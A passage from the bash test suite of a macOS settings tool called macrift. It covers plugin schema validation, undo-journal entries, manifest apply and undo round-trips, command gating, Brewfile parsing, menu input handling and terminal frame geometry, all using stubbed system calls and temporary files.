    if _plugin_cli_restore >/dev/null 2>&1; then ok "restore: idempotent when already installed"; else no "restore: idempotent"; fi

    # --- restore: empty lockfile is a no-op ---
    _plugin_cli_remove sample-plugin >/dev/null 2>&1
    eq "lockfile fully empty before restore-empty test" \
       "$(jq -r '.plugins | length' "$MACRIFT_PLUGINS_LOCK" 2>/dev/null)" "0"
    if _plugin_cli_restore >/dev/null 2>&1; then ok "restore: empty lockfile no-op"; else no "restore: empty lockfile no-op"; fi

    # --- restore: missing lockfile is an error ---
    saved_lock="$MACRIFT_PLUGINS_LOCK"
    MACRIFT_PLUGINS_LOCK="$CLI_SBX/nonexistent.json"
    if _plugin_cli_restore >/dev/null 2>&1; then no "restore: missing lockfile errors"; else ok "restore: missing lockfile errors"; fi
    MACRIFT_PLUGINS_LOCK="$saved_lock"

    # Cleanup
    rm -rf "$CLI_SBX" "$(dirname "$FX_REPO")"
    MACRIFT_PLUGINS_DIR="$saved_pd"
    MACRIFT_PLUGINS_LOCK="$saved_lk"
    unset MACRIFT_NO_CONFIRM
fi

# == plugin schema validation (_plugin_schema_check) ==
# Mirrors schemas/plugin.schema.json — guards against the validator drifting
# from the schema. Fixtures must stay clean; representative violations must fire.
printf '== plugin schema validation ==\n'
SC="$PT/schema"
sc_check() { # name json want-substring (empty want = expect clean)
  local d="$SC/$1"; mkdir -p "$d"; printf '%s' "$2" > "$d/plugin.json"
  local out rc; out=$(_plugin_schema_check "$d"); rc=$?
  if [[ -z "$3" ]]; then
    if (( rc == 0 )); then ok "schema: $1 clean"; else no "schema: $1 clean" "got: $out"; fi
  elif (( rc != 0 )) && grep -q "$3" <<<"$out"; then
    ok "schema: $1 → $3"
  else
    no "schema: $1 → $3" "rc=$rc got: $out"
  fi
}
GOOD='{"name":"good-plug","version":"1.0.0","description":"d","compat":{"macrift_min":"26.05","macrift_api":1},"menu":{"section":"X","entry":"E","function":"f"}}'
sc_check valid       "$GOOD" ""
sc_check badjson     '{not json'                                                                                                                                                              "not valid JSON"
sc_check badsemver   '{"name":"x-y","version":"1.0","description":"d","compat":{"macrift_min":"26.05","macrift_api":1},"menu":{"section":"X","entry":"E","function":"f"}}'                       "version: not semver"
sc_check badname     '{"name":"Bad_Name","version":"1.0.0","description":"d","compat":{"macrift_min":"26.05","macrift_api":1},"menu":{"section":"X","entry":"E","function":"f"}}'               "name: not kebab-case"
sc_check nodesc      '{"name":"x-y","version":"1.0.0","compat":{"macrift_min":"26.05","macrift_api":1},"menu":{"section":"X","entry":"E","function":"f"}}'                                      "missing required field: description"
sc_check unknown     '{"name":"x-y","version":"1.0.0","description":"d","bogus":1,"compat":{"macrift_min":"26.05","macrift_api":1},"menu":{"section":"X","entry":"E","function":"f"}}'           "unknown field: bogus"
sc_check apiZero     '{"name":"x-y","version":"1.0.0","description":"d","compat":{"macrift_min":"26.05","macrift_api":0},"menu":{"section":"X","entry":"E","function":"f"}}'                     "macrift_api: must be an integer"
sc_check menuBoth    '{"name":"x-y","version":"1.0.0","description":"d","compat":{"macrift_min":"26.05","macrift_api":1},"menu":{"section":"X","parent":"tweaks","entry":"E","function":"f"}}'   "mutually exclusive"
sc_check menuNeither '{"name":"x-y","version":"1.0.0","description":"d","compat":{"macrift_min":"26.05","macrift_api":1},"menu":{"entry":"E","function":"f"}}'                                   "exactly one of section or parent"
sc_check badParent   '{"name":"x-y","version":"1.0.0","description":"d","compat":{"macrift_min":"26.05","macrift_api":1},"menu":{"parent":"nope","entry":"E","function":"f"}}'                   "menu.parent: not a built-in"
sc_check badFunc     '{"name":"x-y","version":"1.0.0","description":"d","compat":{"macrift_min":"26.05","macrift_api":1},"menu":{"section":"X","entry":"E","function":"9bad"}}'                  "menu.function: not a valid bash identifier"
# the shipped fixtures must validate clean against the schema
if _plugin_schema_check "$ROOT/tests/fixtures/sample-plugin" >/dev/null; then ok "schema: sample-plugin fixture clean"; else no "schema: sample-plugin fixture clean"; fi
if _plugin_schema_check "$ROOT/tests/fixtures/other-plugin"  >/dev/null; then ok "schema: other-plugin fixture clean";  else no "schema: other-plugin fixture clean";  fi

# == core engine (common.sh) ==
# The change engine — journal, drift classification, the nvram/chflags maps that
# undo inverts. MACRIFT_NO_INIT lets us source common.sh for its functions alone:
# no errexit, no traps, no menu temp file. Real macOS reads (defaults/nvram) are
# avoided by testing the pure seams and the journal writer directly.
printf '== core engine (common.sh) ==\n'
ENG_STATE="$(mktemp -d)"
export MACRIFT_NO_INIT=1 MACRIFT_OS_VER="14.0" MACRIFT_STATE_DIR="$ENG_STATE" \
       MACRIFT_SESSION="2606-test" MACRIFT_DRY_RUN=false
# shellcheck disable=SC1091
source "$ROOT/common.sh"

# Compact apply must retain detailed logs, failures, and undo journal entries.
compact_apply_probe() (
    local MACRIFT_COMPACT_APPLY=true MACRIFT_LOG="$ENG_STATE/compact.log"
    local -A MACRIFT_APPLY_CATEGORIES=() MACRIFT_APPLY_COUNTS=()
    local -a MACRIFT_APPLY_ORDER=(Dock Finder)
    local first='Dock test|false|true|com.apple.dock|test|-bool'
    local second='Finder test|false|true|com.apple.finder|test|-bool'
    MACRIFT_APPLY_CATEGORIES["$first"]=Dock
    MACRIFT_APPLY_CATEGORIES["$second"]=Finder
    AUDIT_ENTRIES=("$first" "$second")
    _defaults_cmd() { [[ "$2" == com.apple.dock ]]; }
    # This probe tests output reporting; native recovery has isolated tests.
    _recovery() {
        case "$1" in
            prepare-setting) printf '%s' "$3" ;;
            finish)
                if [[ "$3" == applied ]]; then
                    _journal_append default "$2" com.apple.dock test -bool true false
                fi ;;
            append) python3 "$MACRIFT_DIR/lib/recovery.py" append "$MACRIFT_JOURNAL" "$MACRIFT_SESSION" "$MACRIFT_OS_VER" ;;
        esac
    }

    apply_audited_defaults
)
compact_output=$(compact_apply_probe)
if [[ "$compact_output" == *'Dock — 1'* && "$compact_output" == *'Failed: Finder test'* && "$compact_output" == *'1 applied, 1 failed'* ]]; then
    ok "compact apply: category totals and failures remain visible"
else
    no "compact apply: category totals and failures remain visible" "$compact_output"
fi
if [[ "$compact_output" != *'Dock test →'* ]] && grep -q 'Dock test → true' "$ENG_STATE/compact.log"; then
    ok "compact apply: individual successes go to log"
else
    no "compact apply: individual successes go to log"
fi
eq "compact apply: successful write remains journaled" "$(jq -r '.label' "$MACRIFT_JOURNAL")" "Dock test"
: > "$MACRIFT_JOURNAL"

eq "mouse: wheel up navigates up" "$(_mouse_wheel_key '64;12;4M')" up
eq "mouse: wheel down navigates down" "$(_mouse_wheel_key '65;12;4M')" down
eq "mouse: click does not activate an item" "$(_mouse_wheel_key '0;12;4M')" ''
eq "mouse: release does not activate an item" "$(_mouse_wheel_key '0;12;4m')" ''
eq "mouse: incomplete report ignored" "$(_mouse_wheel_key '64;12;')" ''

# Real byte-stream parser: bursts are batched without swallowing the next key.
wheel_burst_probe() (
    local data="$1" key="" file="$ENG_STATE/wheel-input"
    printf '%s' "$data" > "$file"
    exec {MACRIFT_INPUT_FD}<"$file"
    MACRIFT_PENDING_EVENT_READY=false
    _read_key key
    printf '%s:%s' "$key" "$MACRIFT_SCROLL_STEPS"
    _read_key key
    printf '/%s:%s' "$key" "$MACRIFT_SCROLL_STEPS"
    exec {MACRIFT_INPUT_FD}<&-
)
eq "wheel burst: batch and preserve Space" \
    "$(wheel_burst_probe $'\e[<65;1;1M\e[<65;1;1M\e[<65;1;1M ')" 'down:3/space:1'
eq "wheel burst: reversal takes precedence and preserves Enter" \
    "$(wheel_burst_probe $'\e[<65;1;1M\e[<65;1;1M\e[<64;1;1M\e[<64;1;1M\n')" 'up:2/enter:1'
eq "wheel burst: preserve arrow after scrolling" \
    "$(wheel_burst_probe $'\e[<65;1;1M\e[D')" 'down:1/left:1'
eq "wheel burst: keyboard movement stays single step" \
    "$(wheel_burst_probe $'\e[B\e[B')" 'down:1/down:1'

# Cursor persistence compares complete IDs, including section context.
if (
    MENU_STATE_FILE="$ENG_STATE/menu-position"
    _menu_pos_set DNS 2
    _menu_pos_set 'Apply DNS' 7
    _menu_pos_set 'macrift › DNS' 3
    [[ "$(_menu_pos_get DNS)" == 2 && "$(_menu_pos_get 'Apply DNS')" == 7 && "$(_menu_pos_get 'macrift › DNS')" == 3 ]]
); then
    ok "menu positions: overlapping names stay independent"
else
    no "menu positions: overlapping names stay independent"
fi
if (
    local_empty="$ENG_STATE/empty-input"; : > "$local_empty"
    exec {MACRIFT_INPUT_FD}<"$local_empty"
    MACRIFT_PENDING_EVENT_READY=false; MACRIFT_RESIZED=false
    if _read_key eof_key; then exit 1; fi
); then
    ok "terminal input: EOF returns failure"
else
    no "terminal input: EOF returns failure"
fi
restore_output=$(MACRIFT_UI_STTY='' _terminal_restore 2>&1)
if [[ "$restore_output" == *$'\e[?2026l'* && "$restore_output" == *$'\e[?1000l'* && "$restore_output" == *$'\e[?1006l'* && "$restore_output" == *$'\e[?25h'* ]]; then
    ok "terminal restore: disables sync and mouse, restores cursor"
else no "terminal restore: disables sync and mouse, restores cursor"; fi

# The menu reducer is independent from terminal input and rendering.
menu_reducer_probe() (
    local -A model=([cursor]=0 [depth]=2 [result]=0 [done]=false)
    local -a actions=(1 2 0)
    _menu_handle_key model actions down 99
    [[ "${model[cursor]}" == 2 ]] || exit 1
    _menu_handle_key model actions up 99
    [[ "${model[cursor]}" == 0 ]] || exit 1
    _menu_handle_key model actions down 1
    _menu_handle_key model actions enter
    [[ "${model[result]}" == 2 && "${model[done]}" == true ]]
)
if menu_reducer_probe; then
    ok "menu model: batched movement clamps and selects"
else
    no "menu model: batched movement clamps and selects"
fi
menu_back_probe() (
    local -A model=([cursor]=0 [depth]=1 [result]=0 [done]=false)
    local -a actions=(1 2 0)
    _menu_handle_key model actions left
    [[ "${model[done]}" == false ]] || exit 1
    model[depth]=2
    _menu_handle_key model actions esc
    [[ "${model[done]}" == true && "${model[result]}" == 0 ]]
)
if menu_back_probe; then
    ok "menu model: back respects menu depth"
else
    no "menu model: back respects menu depth"
fi
menu_render_probe() (
    local -A model=(
        [widest_label]=5 [title_width]=9 [last_row]=2 [chrome]=5
        [cursor]=1 [top]=0 [first_draw]=true [heading]=Test
        [subtitle]='' [detail]=false [hide_back]=true [hint]=Keys
    )
    local -a items=(One Two Back) notes=()
    _menu_measure model
    local before; before=$(declare -p model)
    _menu_render model items notes >/dev/null 2>&1
    [[ "$(declare -p model)" == "$before" ]]
)
if menu_render_probe; then
    ok "menu renderer: state remains unchanged"
else
    no "menu renderer: state remains unchanged"
fi

# Menu-specific notes must not remain visible to the next/nested menu.
description_scope_probe() (
    local -a descriptions=("Specific action" "") MENU_DESCRIPTIONS=()
    # shellcheck disable=SC2329 # Invoked indirectly by _menu_with_descriptions.
    show_menu() { printf '%s' "${MENU_DESCRIPTIONS[0]:-none}"; }
    _menu_with_descriptions Test descriptions One Two Back
    printf '/%s' "${MENU_DESCRIPTIONS[0]:-none}"
)
eq "menu descriptions: confined to one menu call" "$(description_scope_probe)" 'Specific action/none'

# --- _drift_state: pure classification (held / reverted / drifted) ---
eq "drift: held when live matches value"         "$(_drift_state true true false 0)"  "held"
eq "drift: reverted to unset (old_null=1)"        "$(_drift_state default true '' 1)"   "reverted"
eq "drift: reverted to prior value (old_null=0)"  "$(_drift_state false true false 0)"  "reverted"
eq "drift: drifted to a third value"              "$(_drift_state maybe true false 0)"  "drifted"
eq "drift: not reverted when live != recorded old" "$(_drift_state x true false 0)"     "drifted"

# --- nvram / chflags forward maps (undo inverts these) ---
eq "nvram byte: true → %00"   "$(_nvram_byte_for_bool true)"  "%00"
eq "nvram byte: false → %01"  "$(_nvram_byte_for_bool false)" "%01"
eq "chflags: true → nohidden" "$(_chflags_for_visible true)"  "nohidden"
eq "chflags: false → hidden"  "$(_chflags_for_visible false)" "hidden"

# --- _json_escape ---
eq "json escape: double quote" "$(_json_escape 'a"b')"             'a\"b'
eq "json escape: backslash"    "$(_json_escape 'a\b')"             'a\\b'
eq "json escape: tab"          "$(_json_escape "$(printf 'a\tb')")" 'a\tb'
eq "json escape: newline"      "$(_json_escape "$(printf 'a\nb')")" 'a\nb'

# --- _journal_append: JSONL shape + old null-vs-string semantics ---
_journal_append default "Autohide Dock" com.apple.dock autohide -bool true false
_journal_append default "Show ext" NSGlobalDomain AppleShowAllExtensions -bool true default
_journal_append_dotfile "$ROOT/x" "$HOME/.macrift-test-zshrc" "/tmp/zshrc.bak"
_journal_append_dotfile "$ROOT/y" "$HOME/.macrift-test-gitconfig" ""

eq "journal: one line per append" "$(wc -l < "$MACRIFT_JOURNAL" | tr -d ' ')" "4"
if jq -e . "$MACRIFT_JOURNAL" >/dev/null 2>&1; then ok "journal: all lines valid JSON"; else no "journal: all lines valid JSON"; fi
eq "journal: prior value recorded as string"    "$(jq -r 'select(.key=="autohide").old' "$MACRIFT_JOURNAL")"               "false"
eq "journal: unset prior recorded as JSON null" "$(jq -r 'select(.key=="AppleShowAllExtensions").old' "$MACRIFT_JOURNAL")" "null"
eq "journal: dotfile bak recorded as string"    "$(jq -r 'select((.dest // "")|test("zshrc")).old' "$MACRIFT_JOURNAL")"     "/tmp/zshrc.bak"
eq "journal: dotfile no-bak recorded as null"   "$(jq -r 'select((.dest // "")|test("gitconfig")).old' "$MACRIFT_JOURNAL")"  "null"
eq "journal: session stamped on every entry"    "$(jq -r '.session' "$MACRIFT_JOURNAL" | sort -u)"                         "2606-test"
eq "journal: kinds preserved"                   "$(jq -r '.kind' "$MACRIFT_JOURNAL" | sort -u | paste -sd, -)"             "default,dotfile"

# --- manifest apply: dotfile round-trip (apply → drift → undo) ---
# Re-stub the interactive seams that `source common.sh` replaced with the real
# (tty-reading) versions, so the apply runs unattended.
confirm() { return 0; }
wait_enter() { :; }
MF_DIR="$(mktemp -d)"; MF_HOME="$(mktemp -d)"
mkdir -p "$MF_DIR/dotfiles"
printf 'managed\n' > "$MF_DIR/dotfiles/.testrc"
cat > "$MF_DIR/macrift.json" <<JSON
{ "dotfile": [ { "src": "dotfiles/.testrc", "dest": "$MF_HOME/.testrc" } ] }
JSON
: > "$MACRIFT_JOURNAL"
MACRIFT_SESSION="2606-mf" manifest_apply_cli "$MF_DIR/macrift.json" >/dev/null 2>&1
eq "manifest: dotfile copied to dest"       "$(cat "$MF_HOME/.testrc" 2>/dev/null)"                         "managed"
eq "manifest: dotfile journaled by dest"    "$(jq -r 'select(.kind=="dotfile").dest' "$MACRIFT_JOURNAL")"  "$MF_HOME/.testrc"
eq "manifest: dotfile old=null (no prior)"  "$(jq -r 'select(.kind=="dotfile").old' "$MACRIFT_JOURNAL")"   "null"
journal_undo_cli "2606-mf" >/dev/null 2>&1
if [[ -e "$MF_HOME/.testrc" ]]; then no "manifest: undo removes copied dotfile"; else ok "manifest: undo removes copied dotfile"; fi
rm -rf "$MF_DIR" "$MF_HOME"

# --- manifest build helper: defaults + brew + dotfile + plist + command ---
mb_entries="$(mktemp)"; mb_brew="$(mktemp)"; mb_dot="$(mktemp)"; mb_plist="$(mktemp)"; mb_cmd="$(mktemp)"
printf 'Autohide Dock|true|true|com.apple.dock|autohide|-bool\n' > "$mb_entries"
printf 'ripgrep\tformula\t\nThings\tmas\t904280696\n' > "$mb_brew"
printf 'dotfiles/.zshrc\t~/.zshrc\n' > "$mb_dot"
printf 'com.googlecode.iterm2\tplists/iterm2.plist\n' > "$mb_plist"
printf 'demo\techo hi\techo bye\tDemo\n' > "$mb_cmd"
mb_json="$(_manifest_build_json host "$mb_entries" "$mb_brew" "$mb_dot" "$mb_plist" "$mb_cmd")"
eq "build: defaults captured"   "$(jq -r '.defaults[0].key' <<<"$mb_json")"                       "autohide"
eq "build: brew formula"        "$(jq -r '.brew[0].name' <<<"$mb_json")"                          "ripgrep"
eq "build: brew mas keeps id"   "$(jq -r '.brew[] | select(.source=="mas").id' <<<"$mb_json")"    "904280696"
# shellcheck disable=SC2088  # literal ~ is the expected manifest value, not a path to expand
eq "build: dotfile section"     "$(jq -r '.dotfile[0].dest' <<<"$mb_json")"                       "~/.zshrc"
eq "build: plist section"       "$(jq -r '.plist[0].domain' <<<"$mb_json")"                       "com.googlecode.iterm2"
eq "build: command run"         "$(jq -r '.command[0].run' <<<"$mb_json")"                        "echo hi"
rm -f "$mb_entries" "$mb_brew" "$mb_dot" "$mb_plist" "$mb_cmd"

# --- journal appends for the new kinds ---
: > "$MACRIFT_JOURNAL"
_journal_append_brew raycast cask "" absent
_journal_append_plist com.googlecode.iterm2 /m/iterm2.plist /bak/iterm2.plist
_journal_append_command demo.id "echo hi" "echo bye"
if jq -e . "$MACRIFT_JOURNAL" >/dev/null 2>&1; then ok "journal (new kinds): valid JSON"; else no "journal (new kinds): valid JSON"; fi
eq "journal brew: source"      "$(jq -r 'select(.kind=="brew").source' "$MACRIFT_JOURNAL")"   "cask"
eq "journal brew: old=absent"  "$(jq -r 'select(.kind=="brew").old' "$MACRIFT_JOURNAL")"      "absent"
eq "journal plist: backup old" "$(jq -r 'select(.kind=="plist").old' "$MACRIFT_JOURNAL")"     "/bak/iterm2.plist"
eq "journal command: undo"     "$(jq -r 'select(.kind=="command").undo' "$MACRIFT_JOURNAL")"  "echo bye"

# --- command apply: gate + run + undo round-trip (harmless temp marker) ---
CMD_MARK="$(mktemp -u)"; CMD_DIR="$(mktemp -d)"
cat > "$CMD_DIR/macrift.json" <<JSON
{ "command": [ { "id": "mark", "label": "mark", "run": "echo x > '$CMD_MARK'", "undo": "rm -f '$CMD_MARK'" } ] }
JSON
: > "$MACRIFT_JOURNAL"
MACRIFT_NO_CONFIRM=true MACRIFT_ALLOW_COMMANDS=false MACRIFT_SESSION=2606-cg manifest_apply_cli "$CMD_DIR/macrift.json" >/dev/null 2>&1
if [[ -e "$CMD_MARK" ]]; then no "command gate: blocked under --no-confirm w/o opt-in"; else ok "command gate: blocked under --no-confirm w/o opt-in"; fi
MACRIFT_NO_CONFIRM=true MACRIFT_ALLOW_COMMANDS=true MACRIFT_SESSION=2606-cr manifest_apply_cli "$CMD_DIR/macrift.json" >/dev/null 2>&1
if [[ -e "$CMD_MARK" ]]; then ok "command apply: runs with opt-in"; else no "command apply: runs with opt-in"; fi
eq "command apply: journaled" "$(jq -r 'select(.kind=="command").id' "$MACRIFT_JOURNAL")" "mark"
MACRIFT_NO_CONFIRM=true MACRIFT_ALLOW_COMMANDS=true journal_undo_cli "2606-cr" >/dev/null 2>&1
if [[ -e "$CMD_MARK" ]]; then no "command undo: runs inverse (removes marker)"; else ok "command undo: runs inverse (removes marker)"; fi
rm -rf "$CMD_DIR"; rm -f "$CMD_MARK"

# --- security: DNS change journals a command entry (stubbed networksetup) ---
: > "$MACRIFT_JOURNAL"
source "$ROOT/security/menu.sh"
_active_service() { echo "Wi-Fi"; }
networksetup() {
    case "$1" in
        -getdnsservers) echo "There aren't any DNS Servers set on Wi-Fi." ;;
        -setdnsservers) : ;;
    esac
}
MACRIFT_DRY_RUN=false _apply_dns "Cloudflare" 1.1.1.1 1.0.0.1 >/dev/null 2>&1
eq "dns journal: id"                 "$(jq -r 'select(.kind=="command").id' "$MACRIFT_JOURNAL")"   "dns:Wi-Fi"
eq "dns journal: undo restores DHCP" "$(jq -r 'select(.kind=="command").undo' "$MACRIFT_JOURNAL")" "networksetup -setdnsservers Wi-Fi Empty"
unset -f networksetup _active_service

# --- apps: brew bundle journals newly installed packages (stubbed brew) ---
: > "$MACRIFT_JOURNAL"
source "$ROOT/apps/brew.sh"
BB_PHASE=before
brew() {
    case "$1 $2" in
        "list --formula") if [[ "$BB_PHASE" == before ]]; then echo jq; else printf 'jq\nripgrep\n'; fi ;;
        "list --cask")    if [[ "$BB_PHASE" == after ]]; then echo raycast; fi ;;
        "bundle --quiet") BB_PHASE=after ;;
    esac
}
_brew_bundle_install /dev/null >/dev/null 2>&1
eq "bundle journal: new formula" "$(jq -r 'select(.kind=="brew" and .source=="formula").name' "$MACRIFT_JOURNAL")" "ripgrep"
eq "bundle journal: new cask"    "$(jq -r 'select(.kind=="brew" and .source=="cask").name' "$MACRIFT_JOURNAL")" "raycast"
unset -f brew

# --- Brewfile tokenizer: kinds, optional flag, descriptions ---
_brewfile_parse_line 'brew "fzf"'
eq "tokenizer: formula, no comment"  "$BF_KIND/$BF_NAME/$BF_OPTIONAL/$BF_DESC" "formula/fzf/0/"
_brewfile_parse_line 'brew "zoxide"               # smarter cd — jumps to frecent dirs'
eq "tokenizer: description captured" "$BF_DESC" "smarter cd — jumps to frecent dirs"
_brewfile_parse_line 'brew "node"                 # optional'
eq "tokenizer: bare optional"        "$BF_OPTIONAL/$BF_DESC" "1/"
_brewfile_parse_line 'cask "aerospace"  # optional — from nikitabobko/tap (taps above)'
eq "tokenizer: optional with prose"  "$BF_OPTIONAL/$BF_DESC" "1/from nikitabobko/tap (taps above)"
_brewfile_parse_line 'mas "Xcode", id: 497799835 # optional'
eq "tokenizer: mas id + optional"    "$BF_KIND/$BF_ID/$BF_OPTIONAL" "mas/497799835/1"
_brewfile_parse_line 'tap "nikitabobko/tap"   # aerospace tiling WM'
eq "tokenizer: tap description"      "$BF_KIND/$BF_DESC" "tap/aerospace tiling WM"
if _brewfile_parse_line '# just a comment'; then no "tokenizer: comment rejected"; else ok "tokenizer: comment rejected"; fi
if _brewfile_parse_line '   '; then no "tokenizer: blank rejected"; else ok "tokenizer: blank rejected"; fi

# Search review: deselection, cancellation and editing never run installers.
review_probe() (
    local mode="$1"
    local -a fzf_lines=('one [CLI]' 'two [Apps]') brew_lines=('brew "one"' 'cask "two"')
    local selected=$'one [CLI]\ntwo [Apps]'
    local -a SEARCH_REVIEW_LINES=()
    clear() { :; }; crumb_push() { :; }; crumb_pop() { :; }
    show_multiselect() {
        [[ "$mode" == cancel-list ]] && return 0
        printf '%s\n' 'two [Apps]'
    }
    show_menu() { [[ "$mode" == cancel-confirm ]] && echo 0 || echo 1; }
    _review_search_packages >/dev/null
    printf '%s' "${SEARCH_REVIEW_LINES[*]}"
)
eq "search review: unchecked package excluded" "$(review_probe install)" 'cask "two"'
eq "search review: cancel list installs nothing" "$(review_probe cancel-list)" ''
eq "search review: cancel confirmation installs nothing" "$(review_probe cancel-confirm)" ''

# Installed editors sort before installable ones; selection still dispatches
# through the original editor identifier after reordering.
editor_picker_probe() (
    source "$ROOT/customize/editor.sh"
    local mode="$1" dir
    dir=$(mktemp -d "$ENG_STATE/editor-XXXXXX")
    check_homebrew() { return 0; }
    crumb_push() { :; }; crumb_pop() { :; }; clear() { :; }
    _menu_pos_set() { printf '%s:%s' "$1" "$2" > "$dir/cursor"; }
    _editor_installed() { [[ "$mode" == zed && "$1" == Zed ]]; }
    _editor_cli() { :; }
    _editor_settings() { printf /unused/settings.json; }
    apply_editor_config() { printf '%s' "$1" > "$dir/selected"; }
    show_menu() {
        if [[ -f "$dir/menu" ]]; then echo 0; return; fi
        shift
        printf '%s\n' "$@" > "$dir/menu"
        echo 1
    }
    editor_menu
    printf '%s|' "$(cat "$dir/selected")"
    head -2 "$dir/menu" | paste -sd '|' -
    cat "$dir/cursor"
    if grep -q 'Install extensions' "$dir/menu"; then printf '|unexpected extensions'; fi
)
eq "editor picker: installed Zed is first and selected" \
    "$(editor_picker_probe zed)" $'Zed|## Installed|Zed\neditor-picker:0'
eq "editor picker: no installed editors keeps install choices" \
    "$(editor_picker_probe none)" $'VSCode|## Available to install|VS Code\x1f\neditor-picker:0'

# --- launchd: agent install journals a removal undo ---
: > "$MACRIFT_JOURNAL"
LA_TMP="$(mktemp -d)"
# shellcheck disable=SC2329  # invoked indirectly via write_launch_agent
launchctl() { :; }
write_launch_agent "$LA_TMP/test.plist" com.macrift.test /bin/echo "$LA_TMP/test.log" Background --daemon
if [[ -f "$LA_TMP/test.plist" ]]; then ok "launchd: plist written"; else no "launchd: plist written"; fi
eq "launchd journal: undo removes agent" \
   "$(jq -r 'select(.id=="launchd:com.macrift.test").undo' "$MACRIFT_JOURNAL")" \
   "launchctl bootout gui/\$UID/com.macrift.test 2>/dev/null; rm -f $LA_TMP/test.plist"
unset -f launchctl
rm -rf "$LA_TMP"

# --- dry-run journals nothing ---
: > "$MACRIFT_JOURNAL"
MACRIFT_DRY_RUN=true _journal_append default "x" com.apple.dock tilesize -int 48 36
eq "journal: dry-run writes nothing" "$(wc -l < "$MACRIFT_JOURNAL" | tr -d ' ')" "0"

rm -rf "$ENG_STATE"
unset MACRIFT_NO_INIT MACRIFT_STATE_DIR MACRIFT_JOURNAL MACRIFT_SESSION MACRIFT_DRY_RUN

# == tui frame geometry ==
# Every interactive widget repositions with \033[NA between frames; N must
# equal the number of lines the frame paints, or redraws smear. These render
# each widget headlessly (stubbed _read_key) and compare the reposition count
# against the lines actually painted in frame 1 — so a chrome line added
# without updating total_lines/redraw_lines fails here instead of on screen.
printf '\n== tui frame geometry ==\n'
TFG="$(mktemp -d)"
cat > "$TFG/driver.sh" <<'DRIVER'
source "$MACRIFT_DIR/common.sh"
MENU_STATE_FILE="$TFG/menu-state"
_ui_start() { :; }
_ui_end()   { :; }
confirm()    { return 1; }
wait_enter() { :; }
_read_key() {
    MACRIFT_SCROLL_STEPS=1
    local k
    k=$(head -1 "$TFG/keys" 2>/dev/null)
    if [[ -n "$k" ]]; then
        tail -n +2 "$TFG/keys" > "$TFG/keys.t" && mv "$TFG/keys.t" "$TFG/keys"
        [[ "$k" == resize ]] && TFG_RESIZED=true
        printf -v "$1" '%s' "$k"
    else
        printf -v "$1" '%s' enter
    fi
}
# Resize tests shrink the terminal after the first frame.
if [[ "${TFG_RESIZE_TEST:-}" == 1 ]]; then
    tput() {
        case "$1" in
            cols) [[ "${TFG_RESIZED:-false}" == true ]] && echo 40 || echo 80 ;;
            lines) [[ "${TFG_RESIZED:-false}" == true ]] && echo 14 || echo 28 ;;
            *) command tput "$@" 2>/dev/null ;;
        esac
    }
fi
# Deterministic terminal size for scroll tests
if [[ -n "${TFG_LINES:-}" ]]; then
    tput() { case "$1" in lines) echo "$TFG_LINES";; cols) echo 80;; *) command tput "$@" 2>/dev/null;; esac; }
fi
MACRIFT_CRUMBS=()
for ((i = 0; i < ${TFG_DEPTH:-1}; i++)); do MACRIFT_CRUMBS+=("crumb$i"); done
# A menu that pushed its own crumb has itself as the last element
[[ -n "${TFG_TITLE:-}" && ${#MACRIFT_CRUMBS[@]} -gt 0 ]] && \
    MACRIFT_CRUMBS[$(( ${#MACRIFT_CRUMBS[@]} - 1 ))]="$TFG_TITLE"
source "$MACRIFT_DIR/tweaks/menu.sh"
AUDIT_ENTRIES=("Item A|true|false|x" "Item B|false|true|x" "---|||" "Item C~warn|true|false|x" "Item D|true|false|x" "Already matching|true|true|x")
multiselect_installed_probe() {
    local MULTISELECT_INSTALLED=$'installed one\ninstalled two'
    show_multiselect "Packages" "one~First note" "two~Second note"
}
multiselect_optional_probe() {
    local MULTISELECT_OPTIONAL=" 2 "
    show_multiselect "Packages" "one~First note" "---" "two~Second note"
}
menu_description_probe() {
    local -a MENU_DESCRIPTIONS=("First action" "Second action")
    show_menu "T" "A" "B" "Back"
}
wizard_scroll_probe() {
    AUDIT_ENTRIES=()
    local index
    for ((index=1; index<=30; index++)); do
        AUDIT_ENTRIES+=("Row $index~Detail|false|true|test|key|-bool")
        AUDIT_ENTRIES+=("---|---|---|---|---|---")
    done
    _tweak_wizard "Long category:0:60"
}
wizard_selection_probe() {
    confirm() { return 0; }
    _tweak_wizard "Cat:0:6" >/dev/null
    printf 'APPLY=%s RESET=%s\n' "${#TWEAK_SELECTION[@]}" "${#TWEAK_RESETS[@]}"
}
"$@"
DRIVER
_frame_geom() { # name depth title keys widget-and-args...
    local name="$1" depth="$2" wtitle="$3" keys="$4"; shift 4
    # shellcheck disable=SC2086  # keys is a space-separated list on purpose
    read -ra key_list <<< "$keys"
    printf '%s\n' "${key_list[@]}" > "$TFG/keys"
    local out
    out=$(env MACRIFT_NO_INIT=1 MACRIFT_THEME=dark TERM=xterm-256color \
          MACRIFT_DIR="$ROOT" TFG="$TFG" TFG_DEPTH="$depth" TFG_TITLE="$wtitle" \
          "$BASH" "$TFG/driver.sh" "$@" 2>&1 >/dev/null)
    local n painted frame1
    n=$(printf '%s' "$out" | LC_ALL=C grep -oa $'\033\[[0-9]*A' | head -1 | tr -dc '0-9')
    frame1="${out%%$'\033[?2026l'*}"
    painted=$(printf '%s' "$frame1" | wc -l | tr -d ' ')
    if [[ -n "$n" && "$painted" == "$n" ]]; then
        ok "$name"
    else
        no "$name" "frame paints $painted lines, reposition says ${n:-none}"
    fi
}
_frame_geom "geometry: menu, inline description" 2 "T" "down" menu_description_probe
_frame_geom "geometry: menu, scrolling subtitle" 2 "T" "down" show_menu "T"$'\x1f'"Explanation" Item{1..30} "Back"
_frame_geom "geometry: menu, hidden Back"     2 "T" "down"  show_menu "T" "A" "B" "C" "Back"
_frame_geom "geometry: menu, Exit + subtitle" 1 "m" "down"  show_menu "m"$'\x1f'"sub" "A" "B" "Exit"
_frame_geom "geometry: menu, crumb path"      4 "T" "down"  show_menu "T" "A" "B" "Back"
_frame_geom "geometry: menu, scrolling"       2 "T" "down"  show_menu "T" Item{1..30} "Back"
_frame_geom "geometry: multiselect"           2 ""  "space" show_multiselect "MS" "one~note" "## H" "two" "three"
_frame_geom "geometry: wizard"                2 ""  "down"  _tweak_wizard "Cat:0:5"

# Entering/reviewing selects nothing; Space opts in, a second Space selects reset.
for probe in 'enter:0:0' 'space enter:1:0' 'r enter:0:1' 'space space enter:0:0' 'r r enter:0:0' 'a enter:4:0' 'a a enter:0:0'; do
    IFS=: read -r keys expected_apply expected_reset <<< "$probe"
    read -ra key_list <<< "$keys"
    printf '%s\n' "${key_list[@]}" > "$TFG/keys"
